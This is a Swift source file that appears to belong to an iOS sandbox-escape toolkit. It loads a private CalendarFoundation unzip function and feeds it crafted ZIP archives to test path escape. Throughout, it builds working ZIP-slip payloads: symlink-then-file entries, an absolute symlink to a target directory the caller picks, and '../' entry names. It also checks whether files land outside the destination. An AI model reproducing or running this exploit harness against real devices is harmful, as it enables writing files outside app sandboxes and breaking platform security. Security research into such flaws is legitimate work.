/**
 * [INPUT]: dlopen /System/Library/PrivateFrameworks/CalendarFoundation.framework/
 *          CalendarFoundation and dlsym `_UnzipArchive`; Foundation
 *          (FileManager, FileHandle, Data) and Darwin (dlopen/dlsym, errno).
 *          Uses no other project symbol.
 * [OUTPUT]: CalendarZip.run(args:) — the `calzip` builtin. It builds ZIP-slip
 *           archives (an S_IFLNK entry followed by a file whose parent is that
 *           symlink, and a `..`-name variant) inside the app Documents, runs the
 *           LIVE CalendarFoundation extraction on them, and reports whether an
 *           entry landed OUTSIDE the requested destination directory. `info`
 *           reports the loaded image and the resolved symbol address. No other
 *           symbols.
 * [POS]: sandbox-escape lane, CalendarFoundation attachment-unzip probe. Sibling
 *        of SandboxProbes.swift; independent of the kernel R/W command set. It
 *        calls the exact vulnerable sink — `_UnzipArchive`, which on 24A446 runs
 *        BOMCopier with only fatal-error handlers and options
 *        {extractPKZip, sequesterResources, copyResources} — that 24B156 (27.2.1)
 *        rewrote with per-entry containment (`_UnzipArchiveWithLimits`,
 *        lstat/realpath, remove escaping symlinks).
 */
import Darwin
import Foundation

// The calendar attachment-unzip containment probe.
//
// Sink (24A446): CalendarFoundation `_UnzipArchive(NSString* src, NSString* dst)`
// -> BOMCopierCopyWithOptions(copier, src, dst, {extractPKZip:1,
//    sequesterResources:1, copyResources:1}). No per-entry handler inspects where
// an entry resolves, so a ZIP whose first entry is a symlink and whose second
// entry lives under that symlink writes THROUGH the link, outside `dst`.
//
// The probe runs three arms on one destination root so a positive is evidence,
// not a guess:
//   ctl — a plain file entry: must extract INSIDE dst (proves the call works);
//   atk — a relative symlink entry + a file under it: the file lands OUTSIDE
//         dst if the containment gap is live;
//   abs — an absolute symlink entry + a file under it: measures whether the
//         host sandbox lets the escape leave the app container (the cross-app /
//         cross-daemon arm);
//   dotd — a literal `../` entry name: whether BOMCopier sanitizes the name.
enum CalendarZip {

    private static let fwPath =
        "/System/Library/PrivateFrameworks/CalendarFoundation.framework/CalendarFoundation"
    private static let marker = "CALZIP_ESCAPE_OK"

    /// `_UnzipArchive` is (id src, id dst) -> BOOL; each object is passed to
    /// -fileSystemRepresentation, so an NSString path is accepted.
    private typealias FnUnzip = @convention(c) (AnyObject, AnyObject) -> Bool

    private struct Sink {
        let fn: FnUnzip
        let sym: String
        let addr: UnsafeMutableRawPointer
        let handle: UnsafeMutableRawPointer
    }

    private static func loadSink() -> Sink? {
        guard let h = dlopen(fwPath, RTLD_NOW | RTLD_LOCAL) else { return nil }
        // dlsym strips the Mach-O leading underscore of `_UnzipArchive`.
        for name in ["UnzipArchive", "_UnzipArchive"] {
            if let s = dlsym(h, name) {
                return Sink(fn: unsafeBitCast(s, to: FnUnzip.self),
                            sym: name, addr: s, handle: h)
            }
        }
        return nil
    }

    private static func docsDir() -> URL {
        let fm = FileManager.default
        if let u = fm.urls(for: .documentDirectory, in: .userDomainMask).first {
            return u
        }
        return URL(fileURLWithPath: NSTemporaryDirectory())
    }

    // MARK: - minimal stored-method zip writer (symlink-capable)

    /// Stored (method 0) zip with UNIX host metadata so the extractor can tell a
    /// symlink entry from a file entry. The symlink target is the entry payload;
    /// `external attributes` carry S_IFLNK.
    private final class Zip {
        private let fh: FileHandle
        private var entries: [(name: String, crc: UInt32, size: UInt32, off: UInt32,
                              ext: UInt32, made: UInt16)] = []
        private var offset: UInt32 = 0

        private static let table: [UInt32] = {
            var t = [UInt32](repeating: 0, count: 256)
            for i in 0..<256 {
                var c = UInt32(i)
                for _ in 0..<8 { c = (c & 1) != 0 ? (0xEDB88320 ^ (c >> 1)) : (c >> 1) }
                t[i] = c
            }
            return t
        }()
        private static func crc32(_ d: Data) -> UInt32 {
            var c: UInt32 = 0xFFFFFFFF
            for b in d { c = table[Int((c ^ UInt32(b)) & 0xFF)] ^ (c >> 8) }
            return c ^ 0xFFFFFFFF
        }

        private func le16(_ v: UInt16) -> Data { Data([UInt8(v & 0xFF), UInt8((v >> 8) & 0xFF)]) }
        private func le32(_ v: UInt32) -> Data {
            Data([UInt8(v & 0xFF), UInt8((v >> 8) & 0xFF),
                  UInt8((v >> 16) & 0xFF), UInt8((v >> 24) & 0xFF)])
        }

        init(url: URL) throws {
            FileManager.default.createFile(atPath: url.path, contents: nil)
            fh = try FileHandle(forWritingTo: url)
        }

        /// mode: full st_mode. `ext` upper 16 bits = mode, as Info-ZIP writes it.
        func add(_ name: String, _ payload: Data, mode: UInt16) throws {
            let nb = Array(name.utf8)
            let crc = Zip.crc32(payload)
            let size = UInt32(payload.count)
            let ext = UInt32(mode) << 16
            let made: UInt16 = 0x031E                    // UNIX host, spec 3.0
            var h = Data()
            h.append(le32(0x04034b50)); h.append(le16(20)); h.append(le16(0x0800))
            h.append(le16(0)); h.append(le16(0)); h.append(le16(0x21))
            h.append(le32(crc)); h.append(le32(size)); h.append(le32(size))
            h.append(le16(UInt16(nb.count))); h.append(le16(0))
            h.append(contentsOf: nb)
            try fh.write(contentsOf: h)
            try fh.write(contentsOf: payload)
            entries.append((name, crc, size, offset, ext, made))
            offset += UInt32(h.count) + size
        }

        func symlink(_ name: String, target: String) throws {
            try add(name, Data(target.utf8), mode: 0xA1FF)     // S_IFLNK | 0777
        }
        func file(_ name: String, _ s: String) throws {
            try add(name, Data(s.utf8), mode: 0x81A4)          // S_IFREG | 0644
        }

        func finish() throws {
            let cdStart = offset
            var cd = Data()
            for e in entries {
                let nb = Array(e.name.utf8)
                cd.append(le32(0x02014b50)); cd.append(le16(e.made)); cd.append(le16(20))
                cd.append(le16(0x0800)); cd.append(le16(0)); cd.append(le16(0)); cd.append(le16(0x21))
                cd.append(le32(e.crc)); cd.append(le32(e.size)); cd.append(le32(e.size))
                cd.append(le16(UInt16(nb.count))); cd.append(le16(0)); cd.append(le16(0))
                cd.append(le16(0)); cd.append(le16(0)); cd.append(le32(e.ext)); cd.append(le32(e.off))
                cd.append(contentsOf: nb)
            }
            try fh.write(contentsOf: cd)
            var eocd = Data()
            eocd.append(le32(0x06054b50)); eocd.append(le16(0)); eocd.append(le16(0))
            eocd.append(le16(UInt16(entries.count))); eocd.append(le16(UInt16(entries.count)))
            eocd.append(le32(UInt32(cd.count))); eocd.append(le32(cdStart)); eocd.append(le16(0))
            try fh.write(contentsOf: eocd)
            try fh.close()
        }
    }

    // MARK: - helpers

    private static func rmrf(_ path: String) {
        try? FileManager.default.removeItem(atPath: path)
    }

    private static func tree(_ root: String) -> String {
        let fm = FileManager.default
        guard let en = fm.enumerator(atPath: root) else { return "  (absent)\n" }
        var out = ""
        for case let rel as String in en {
            let full = root + "/" + rel
            var st = stat()
            let isLink = lstat(full, &st) == 0 && (st.st_mode & S_IFMT) == S_IFLNK
            var extra = ""
            if isLink, let t = try? fm.destinationOfSymbolicLink(atPath: full) { extra = " -> \(t)" }
            else if let a = try? fm.attributesOfItem(atPath: full),
                    let sz = a[.size] as? Int { extra = " (\(sz) B)" }
            out += "  \(rel)\(isLink ? " [LNK]" : "")\(extra)\n"
        }
        return out.isEmpty ? "  (empty)\n" : out
    }

    private static func readCanary(_ path: String) -> String? {
        guard let d = FileManager.default.contents(atPath: path) else { return nil }
        return String(data: d, encoding: .utf8)
    }

    // MARK: - arms

    private static func arm(_ label: String, zipName: String, dstName: String,
                            build: (Zip) throws -> Void, escaped: [String]) -> String {
        let base = docsDir().appendingPathComponent("calzip")
        let zipURL = base.appendingPathComponent(zipName)
        let dst = base.appendingPathComponent(dstName)
        var out = "── arm \(label) ──────────────────────────────\n"
        rmrf(dst.path)
        try? FileManager.default.createDirectory(at: dst, withIntermediateDirectories: true)
        rmrf(zipURL.path)
        do {
            let z = try Zip(url: zipURL)
            try build(z)
            try z.finish()
        } catch {
            return out + "  zip build failed: \(error)\n"
        }
        guard let sink = loadSink() else {
            return out + "  dlopen/dlsym FAILED (errno=\(errno))\n"
        }
        errno = 0
        let ok = sink.fn(zipURL.path as NSString, dst.path as NSString)
        let e = errno
        out += "  archive : \(zipURL.path)\n"
        out += "  dst     : \(dst.path)\n"
        out += "  call    : _UnzipArchive -> \(ok ? "YES" : "NO")  errno=\(e)\n"
        out += "  dst tree:\n\(tree(dst.path))"
        var escapedHit = false
        for p in escaped {
            if let c = readCanary(p) {
                out += "  ESCAPED : \(p)  content=\(c.trimmingCharacters(in: .whitespacesAndNewlines))\n"
                escapedHit = true
            } else {
                var st = stat()
                let exists = lstat(p, &st) == 0
                out += "  escaped?: \(p)  \(exists ? "present (unreadable)" : "absent")\n"
            }
        }
        out += "  VERDICT : \(escapedHit ? "WRITE OUTSIDE DESTINATION (ZIP-slip live)" : "contained or blocked")\n"
        return out
    }

    static func run(args: [String]) -> String {
        let base = docsDir().appendingPathComponent("calzip")
        try? FileManager.default.createDirectory(at: base, withIntermediateDirectories: true)

        if args.first == "info" || args.first == "load" {
            var o = "CalendarZip — CalendarFoundation attachment-unzip sink\n"
            o += "  framework: \(fwPath)\n"
            if let s = loadSink() {
                o += "  loaded   : YES  symbol=\(s.sym)  addr=\(String(format: "0x%llx", UInt64(UInt(bitPattern: s.addr))))\n"
                o += "  calling convention: (NSString* src, NSString* dst) -> BOOL\n"
            } else {
                o += "  loaded   : NO  errno=\(errno)\n"
            }
            o += "  docs     : \(docsDir().path)\n"
            return o
        }

        let only = args.first
        var out = "CalendarZip — live CalendarFoundation ZIP-slip probe\n"
        out += "  docs: \(docsDir().path)\n"

        if only == nil || only == "all"
            || only == "ctl" || only == "atk" || only == "abs" || only == "dotd" {
            if only == nil || only == "all" || only == "ctl" {
                out += arm("ctl (control: plain file)", zipName: "ctl.zip", dstName: "ctl_dst",
                           build: { try $0.file("hello.txt", "hello\n") },
                           escaped: [])
            }
            if only == nil || only == "all" || only == "atk" {
                out += arm("atk (relative symlink escape)", zipName: "atk.zip", dstName: "atk_dst",
                           build: {
                               try $0.symlink("pivot", target: "../atk_escaped")
                               try $0.file("pivot/canary.txt", marker + "\n")
                           },
                           escaped: [base.appendingPathComponent("atk_escaped/canary.txt").path])
            }
            if only == nil || only == "all" || only == "abs" {
                let target = args.count > 1 && only == "abs" ? args[1] : "/var/tmp"
                out += arm("abs (absolute symlink -> \(target))", zipName: "abs.zip", dstName: "abs_dst",
                           build: {
                               try $0.symlink("pivot", target: target)
                               try $0.file("pivot/calzip_canary.txt", marker + "\n")
                           },
                           escaped: [target + "/calzip_canary.txt"])
            }
            if only == nil || only == "all" || only == "dotd" {
                out += arm("dotd (`../` entry name)", zipName: "dotd.zip", dstName: "dotd_dst",
                           build: { try $0.file("../dotd_escaped/canary.txt", marker + "\n") },
                           escaped: [base.appendingPathComponent("dotd_escaped/canary.txt").path])
            }
            return out
        }

        return out + "usage: calzip [all|ctl|atk|abs [TARGETDIR]|dotd|info]\n"
    }
}
